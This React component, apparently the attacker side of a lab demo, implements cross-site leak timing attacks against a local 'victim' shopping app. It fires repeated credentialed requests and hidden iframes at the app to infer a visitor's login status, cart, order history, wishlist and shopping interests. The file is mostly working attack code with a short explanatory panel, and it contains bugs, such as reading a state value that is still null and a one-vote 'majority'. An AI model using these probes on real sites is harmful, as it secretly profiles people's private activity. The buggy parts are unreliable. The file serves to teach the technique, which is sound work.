import React, { useState } from 'react';

const VICTIM_HOST = 'http://localhost:3000';

// XS-Leak: Timing-based detection on protected endpoints
// Protected endpoints require auth, so they process differently based on login status
const timingBasedLoginDetection = async (attempts = 50) => {
  let timings = [];
  
  for (let i = 0; i < attempts; i++) {
    let start = performance.now();
    try {
      await fetch(`${VICTIM_HOST}/api/cart`, { 
        credentials: 'include',
        mode: 'no-cors'
      });
    } catch (e) {}
    timings.push(performance.now() - start);
  }
  
  const avg = timings.reduce((a, b) => a + b) / timings.length;
  const median = [...timings].sort((a, b) => a - b)[Math.floor(timings.length / 2)];
  
  return {
    method: 'timing',
    avgTime: Math.round(avg * 100) / 100,
    medianTime: Math.round(median * 100) / 100,
    timings: timings.map(t => Math.round(t * 100) / 100),
    // Logged-in users: endpoint executes successfully -> higher latency (data processing)
    // Logged-out users: endpoint returns 401 immediately -> lower latency
    likelyLoggedIn: avg > 8
  };
};

// XS-Leak: Frame-based detection using iframe navigation
const frameBasedLoginDetection = () => {
  return new Promise((resolve) => {
    const iframe = document.createElement('iframe');
    iframe.style.display = 'none';
    
    let loadDetected = false;
    let navigationDetected = false;
    
    // If user is logged in: page might load and redirect, or show cart
    // If user is not logged in: 401 error page
    const onLoad = () => {
      loadDetected = true;
      iframe.remove();
      resolve({
        method: 'frame',
        pageLoaded: true,
        navigationDetected: navigationDetected
      });
    };
    
    const onError = () => {
      loadDetected = true;
      navigationDetected = false;
      iframe.remove();
      resolve({
        method: 'frame',
        pageLoaded: false,
        navigationDetected: false
      });
    };
    
    // Monitor for redirects
    const originalHref = iframe.src;
    setTimeout(() => {
      if (!loadDetected) {
        // No load event after timeout - likely unauthenticated (401 error)
        iframe.remove();
        resolve({
          method: 'frame',
          pageLoaded: false,
          navigationDetected: false
        });
      }
    }, 2000);
    
    iframe.onload = onLoad;
    iframe.onerror = onError;
    iframe.src = `${VICTIM_HOST}/api/cart`;
    document.body.appendChild(iframe);
  });
};

// XS-Leak: Resource timing analysis
// Different endpoints have different latencies based on whether auth succeeds
const resourceTimingDetection = async () => {
  const endpoints = [
    { name: 'cart', url: `${VICTIM_HOST}/api/cart` },
    { name: 'orders', url: `${VICTIM_HOST}/api/orders?page=1` },
    { name: 'wishlist', url: `${VICTIM_HOST}/api/wishlist` }
  ];
  
  const results = {};
  
  for (const endpoint of endpoints) {
    let totalTime = 0;
    const attempts = 30;
    
    for (let i = 0; i < attempts; i++) {
      const start = performance.now();
      try {
        await fetch(endpoint.url, { 
          credentials: 'include',
          mode: 'no-cors'
        });
      } catch (e) {}
      totalTime += (performance.now() - start);
    }
    
    results[endpoint.name] = Math.round((totalTime / attempts) * 100) / 100;
  }
  
  // Calculate average across protected endpoints
  const avgProtectedTime = Object.values(results).reduce((a, b) => a + b) / Object.keys(results).length;
  
  return {
    method: 'resource-timing',
    endpointTimings: results,
    averageTime: Math.round(avgProtectedTime * 100) / 100,
    // Protected endpoints when authenticated have higher latency due to DB lookups
    // When unauthenticated, they return 401 faster
    likelyLoggedIn: avgProtectedTime > 10
  };
};

// XS-Leak: Cache-based detection
// Try to detect if resources are cached (cached = likely previously accessed by logged-in user)
const cacheBasedDetection = async () => {
  const startTime = performance.now();
  
  try {
    const response = await fetch(`${VICTIM_HOST}/api/cart`, { 
      credentials: 'include',
      mode: 'no-cors',
      cache: 'default'
    });
    
    const totalTime = performance.now() - startTime;
    
    return {
      method: 'cache',
      responseTime: Math.round(totalTime * 100) / 100,
      // If user is logged in, endpoint may be cached -> faster
      // If not logged in, always returns 401 -> potentially slower or depends on browser caching
      description: 'First access should be slowest, subsequent accesses faster if cached'
    };
  } catch (e) {
    return { method: 'cache', error: true };
  }
};

// Probing mechanism for behavior profiling
const probe = async (url, attempts = 100) => {
  let total = 0;
  for (let i = 0; i < attempts; i++) {
    let start = performance.now();
    try {
      await fetch(url, { 
        credentials: 'include',
        mode: 'no-cors'
      });
    } catch (e) {
      // Expected due to CORS
    }
    total += (performance.now() - start);
  }
  return Math.round((total / attempts) * 100) / 100;
};

// Rule-based profiling engine
const analyzeTimings = (timings) => {
  // Calculate baseline (minimum timing) from all measurements
  const allTimings = Object.values(timings);
  const baseline = Math.min(...allTimings);
  const average = allTimings.reduce((a, b) => a + b) / allTimings.length;
  
  // Use adaptive thresholds based on actual data
  // Threshold = baseline + small margin (20-30ms difference)
  const THRESHOLD = baseline + 20;
  
  const profile = {
    loggedIn: timings.cart > THRESHOLD || timings.orders > THRESHOLD || timings.wishlist > THRESHOLD,
    hasCart: timings.cart > THRESHOLD,
    hasOrders: timings.orders > THRESHOLD + 10,
    hasWishlist: timings.wishlist > THRESHOLD,
    interestedInElectronics: timings.searchElectronics > THRESHOLD,
    interestedInFashion: timings.searchFashion > THRESHOLD,
    interestedInBooks: timings.searchBooks > THRESHOLD,
    recentlyViewedElectronics: timings.recentElectronics > THRESHOLD,
    recentlyViewedFashion: timings.recentFashion > THRESHOLD,
    recentlyViewedBooks: timings.recentBooks > THRESHOLD
  };

  // Count activity level
  const activities = Object.values(profile).filter(v => v).length;
  profile.activityLevel = activities >= 8 ? 'Very High' : activities >= 5 ? 'High' : activities >= 2 ? 'Medium' : 'Low';
  profile.activityScore = `${activities}/10`;
  profile.debug = {
    baseline: Math.round(baseline * 100) / 100,
    average: Math.round(average * 100) / 100,
    threshold: Math.round(THRESHOLD * 100) / 100
  };

  return profile;
};

function ProfilingEngine() {
  const [profiling, setProfiling] = useState(false);
  const [loginChecking, setLoginChecking] = useState(false);
  const [results, setResults] = useState(null);
  const [loginStatus, setLoginStatus] = useState(null);
  const [timings, setTimings] = useState(null);
  const [xsLeakResults, setXsLeakResults] = useState(null);

  // Run all XS-Leak detection methods
  const runXSLeakDetection = async () => {
    setLoginChecking(true);
    try {
      console.log('🔍 Running XS-Leak detection techniques...');
      
      // Run all XS-Leak methods in parallel
      const [timingResult, resourceResult, cacheResult] = await Promise.all([
        timingBasedLoginDetection(),
        resourceTimingDetection(),
        cacheBasedDetection()
      ]);
      
      // Analyze results
      console.log('Timing-based:', timingResult);
      console.log('Resource timing:', resourceResult);
      console.log('Cache-based:', cacheResult);
      
      // Combine findings
      const loggedInVotes = [
        timingResult.likelyLoggedIn ? 1 : 0,
        resourceResult.likelyLoggedIn ? 1 : 0
      ];
      const loggedInCount = loggedInVotes.reduce((a, b) => a + b);
      const consensus = loggedInCount >= 1; // Majority vote
      
      setXsLeakResults({
        timingBased: timingResult,
        resourceTiming: resourceResult,
        cacheBased: cacheResult,
        consensus: consensus,
        confidence: loggedInCount === 2 ? 'High' : loggedInCount === 1 ? 'Medium' : 'Low'
      });
      
    } catch (error) {
      console.error('❌ Error during XS-Leak detection:', error);
      alert('Error: Make sure victim app is running on localhost:3000');
    }
    setLoginChecking(false);
  };

  const startProfiling = async () => {
    setProfiling(true);
    setResults(null);
    setTimings(null);
    setXsLeakResults(null);

    try {
      // First run XS-Leak detection
      console.log('🔍 Starting profiling with XS-Leak detection...');
      
      const [timingResult, resourceResult] = await Promise.all([
        timingBasedLoginDetection(),
        resourceTimingDetection()
      ]);
      
      setXsLeakResults({
        timingBased: timingResult,
        resourceTiming: resourceResult,
        consensus: timingResult.likelyLoggedIn || resourceResult.likelyLoggedIn
      });

      // Then continue with full behavior profiling
      const cartTime = await probe(`${VICTIM_HOST}/api/cart`);
      console.log('Cart:', cartTime + 'ms');
      
      const ordersTime = await probe(`${VICTIM_HOST}/api/orders?page=1`);
      const ordersPage5Time = await probe(`${VICTIM_HOST}/api/orders?page=5`);
      console.log('Orders (page 5):', ordersPage5Time + 'ms');
      
      const wishlistTime = await probe(`${VICTIM_HOST}/api/wishlist`);
      console.log('Wishlist:', wishlistTime + 'ms');
      
      const searchElectronicsTime = await probe(`${VICTIM_HOST}/api/search?q=iphone`);
      console.log('Search (iPhone):', searchElectronicsTime + 'ms');
      
      const searchFashionTime = await probe(`${VICTIM_HOST}/api/search?q=shoes`);
      console.log('Search (Shoes):', searchFashionTime + 'ms');
      
      const searchBooksTime = await probe(`${VICTIM_HOST}/api/search?q=novel`);
      console.log('Search (Novel):', searchBooksTime + 'ms');
      
      const recentElectronicsTime = await probe(`${VICTIM_HOST}/api/recent/Electronics`);
      console.log('Recent (Electronics):', recentElectronicsTime + 'ms');
      
      const recentFashionTime = await probe(`${VICTIM_HOST}/api/recent/Fashion`);
      console.log('Recent (Fashion):', recentFashionTime + 'ms');
      
      const recentBooksTime = await probe(`${VICTIM_HOST}/api/recent/Books`);
      console.log('Recent (Books):', recentBooksTime + 'ms');

      const measuredTimings = {
        cart: cartTime,
        orders: ordersPage5Time,
        wishlist: wishlistTime,
        searchElectronics: searchElectronicsTime,
        searchFashion: searchFashionTime,
        searchBooks: searchBooksTime,
        recentElectronics: recentElectronicsTime,
        recentFashion: recentFashionTime,
        recentBooks: recentBooksTime
      };

      setTimings(measuredTimings);

      // Analyze and profile
      const profile = analyzeTimings(measuredTimings);
      // Use XS-Leak detected login status
      profile.loggedIn = xsLeakResults.consensus || profile.loggedIn;
      setResults(profile);
      console.log('✅ Profile complete:', profile);

    } catch (error) {
      console.error('❌ Error during profiling:', error);
      alert('Error: Make sure victim app is running on localhost:3000');
    }

    setProfiling(false);
  };

  return (
    <div className="profiler">
      <div className="controls">
        <button onClick={runXSLeakDetection} disabled={loginChecking} className="login-check-btn">
          {loginChecking ? 'Detecting...' : '🔐 Detect Login (XS-Leak)'}
        </button>
        <button onClick={startProfiling} disabled={profiling} className="probe-btn">
          {profiling ? 'Probing...' : '📊 Full Profile'}
        </button>
        <p className="info">Use XS-Leak techniques to detect login status and infer user behavior from timing differences</p>
      </div>

      {xsLeakResults && (
        <div className="login-status">
          <h3>XS-Leak Login Detection</h3>
          <div className="status-result">
            <div className={`status-badge ${xsLeakResults.consensus ? 'logged-in' : 'not-logged-in'}`}>
              {xsLeakResults.consensus ? '✓ LIKELY LOGGED IN' : '✗ LIKELY NOT LOGGED IN'}
            </div>
            <p className="confidence-level">
              <strong>Confidence:</strong> {xsLeakResults.confidence}
            </p>
            
            <div className="xsleak-methods">
              <h4>Detection Methods:</h4>
              
              <div className="method-result">
                <strong>1. Timing-based XS-Leak</strong>
                <p>Protected endpoint response times:</p>
                <ul>
                  <li>Average: {xsLeakResults.timingBased.avgTime}ms</li>
                  <li>Median: {xsLeakResults.timingBased.medianTime}ms</li>
                  <li>Result: {xsLeakResults.timingBased.likelyLoggedIn ? 'Likely logged in (high latency)' : 'Likely not logged in (low latency)'}</li>
                </ul>
                <details>
                  <summary>Show all timings ({xsLeakResults.timingBased.timings.length} samples)</summary>
                  <div className="timing-list">
                    {xsLeakResults.timingBased.timings.slice(0, 10).map((t, i) => (
                      <span key={i}>{t}ms</span>
                    ))}
                    {xsLeakResults.timingBased.timings.length > 10 && (
                      <span>... and {xsLeakResults.timingBased.timings.length - 10} more</span>
                    )}
                  </div>
                </details>
              </div>

              <div className="method-result">
                <strong>2. Resource Timing Analysis</strong>
                <p>Comparing multiple protected endpoints:</p>
                <ul>
                  <li>Cart: {xsLeakResults.resourceTiming.endpointTimings.cart}ms</li>
                  <li>Orders: {xsLeakResults.resourceTiming.endpointTimings.orders}ms</li>
                  <li>Wishlist: {xsLeakResults.resourceTiming.endpointTimings.wishlist}ms</li>
                  <li>Average: {xsLeakResults.resourceTiming.averageTime}ms</li>
                  <li>Result: {xsLeakResults.resourceTiming.likelyLoggedIn ? 'Likely logged in (processing overhead)' : 'Likely not logged in (quick 401)'}</li>
                </ul>
              </div>

              <div className="method-result">
                <strong>3. Cache-based Detection</strong>
                <p>First-access response time: {xsLeakResults.cacheBased.responseTime}ms</p>
                <p className="cache-info">{xsLeakResults.cacheBased.description}</p>
              </div>
            </div>
          </div>
        </div>
      )}

      {timings && (
        <div className="timings">
          <h3>Raw Timings (ms)</h3>
          <div className="timing-grid">
            <div className="timing-item">
              <span>Cart</span>
              <strong>{timings.cart}ms</strong>
            </div>
            <div className="timing-item">
              <span>Orders (page 5)</span>
              <strong>{timings.orders}ms</strong>
            </div>
            <div className="timing-item">
              <span>Wishlist</span>
              <strong>{timings.wishlist}ms</strong>
            </div>
            <div className="timing-item">
              <span>Search: iPhone</span>
              <strong>{timings.searchElectronics}ms</strong>
            </div>
            <div className="timing-item">
              <span>Search: Shoes</span>
              <strong>{timings.searchFashion}ms</strong>
            </div>
            <div className="timing-item">
              <span>Search: Novel</span>
              <strong>{timings.searchBooks}ms</strong>
            </div>
            <div className="timing-item">
              <span>Recent: Electronics</span>
              <strong>{timings.recentElectronics}ms</strong>
            </div>
            <div className="timing-item">
              <span>Recent: Fashion</span>
              <strong>{timings.recentFashion}ms</strong>
            </div>
            <div className="timing-item">
              <span>Recent: Books</span>
              <strong>{timings.recentBooks}ms</strong>
            </div>
          </div>
        </div>
      )}

      {results && (
        <div className="profile">
          <h2>Inferred User Profile</h2>
          <div className="profile-items">
            <div className={`profile-item ${results.loggedIn ? 'positive' : 'negative'}`}>
              <span>Logged In</span>
              <strong>{results.loggedIn ? 'YES' : 'NO'}</strong>
            </div>
            <div className={`profile-item ${results.hasCart ? 'positive' : 'negative'}`}>
              <span>Has Items in Cart</span>
              <strong>{results.hasCart ? 'YES' : 'NO'}</strong>
            </div>
            <div className={`profile-item ${results.hasOrders ? 'positive' : 'negative'}`}>
              <span>Has Order History</span>
              <strong>{results.hasOrders ? 'YES' : 'NO'}</strong>
            </div>
            <div className={`profile-item ${results.hasWishlist ? 'positive' : 'negative'}`}>
              <span>Has Wishlist Items</span>
              <strong>{results.hasWishlist ? 'YES' : 'NO'}</strong>
            </div>
            
            <div className="interests">
              <h4>Interests</h4>
              <div className={`profile-item ${results.interestedInElectronics ? 'positive' : 'negative'}`}>
                <span>Electronics</span>
                <strong>{results.interestedInElectronics ? 'YES' : 'NO'}</strong>
              </div>
              <div className={`profile-item ${results.interestedInFashion ? 'positive' : 'negative'}`}>
                <span>Fashion</span>
                <strong>{results.interestedInFashion ? 'YES' : 'NO'}</strong>
              </div>
              <div className={`profile-item ${results.interestedInBooks ? 'positive' : 'negative'}`}>
                <span>Books</span>
                <strong>{results.interestedInBooks ? 'YES' : 'NO'}</strong>
              </div>
            </div>

            <div className="recency">
              <h4>Recent Activity</h4>
              <div className={`profile-item ${results.recentlyViewedElectronics ? 'positive' : 'negative'}`}>
                <span>Viewed Electronics</span>
                <strong>{results.recentlyViewedElectronics ? 'YES' : 'NO'}</strong>
              </div>
              <div className={`profile-item ${results.recentlyViewedFashion ? 'positive' : 'negative'}`}>
                <span>Viewed Fashion</span>
                <strong>{results.recentlyViewedFashion ? 'YES' : 'NO'}</strong>
              </div>
              <div className={`profile-item ${results.recentlyViewedBooks ? 'positive' : 'negative'}`}>
                <span>Viewed Books</span>
                <strong>{results.recentlyViewedBooks ? 'YES' : 'NO'}</strong>
              </div>
            </div>

            <div className="summary">
              <h4>Activity Level</h4>
              <div className="activity-level">
                {results.activityLevel}
              </div>
              <p className="activity-score">Score: {results.activityScore}</p>
            </div>
          </div>

          <div className="explanation">
            <h3>XS-Leak Techniques Explained</h3>
            <ul>
              <li><strong>Timing-based XS-Leak:</strong> Authenticated requests access protected resources and perform database lookups (slower ~30-100ms), while unauthenticated requests are rejected immediately with 401 (faster ~5ms)</li>
              <li><strong>Resource Timing:</strong> Probes multiple protected endpoints and compares their response times - consistency in higher latency indicates authentication success</li>
              <li><strong>Cache-based Detection:</strong> Measures if resources are cached from previous loads by the authenticated user</li>
              <li><strong>Side-channel Analysis:</strong> Works even when CORS blocks reading response data - timing information still leaks through the browser</li>
              <li><strong>No Direct Data Access:</strong> Attacker never reads the actual response body, only measures timing side-effects</li>
            </ul>
            <p style={{marginTop: '15px', fontSize: '0.85em', color: '#999', lineHeight: '1.6'}}>
              <strong>Key Insight:</strong> Authentication state is detectable through timing differences because authenticated requests must process data (slower), while unauthenticated requests fail immediately (faster). This timing leak reveals sensitive information without direct access.
            </p>
          </div>
        </div>
      )}
    </div>
  );
}

export default ProfilingEngine;
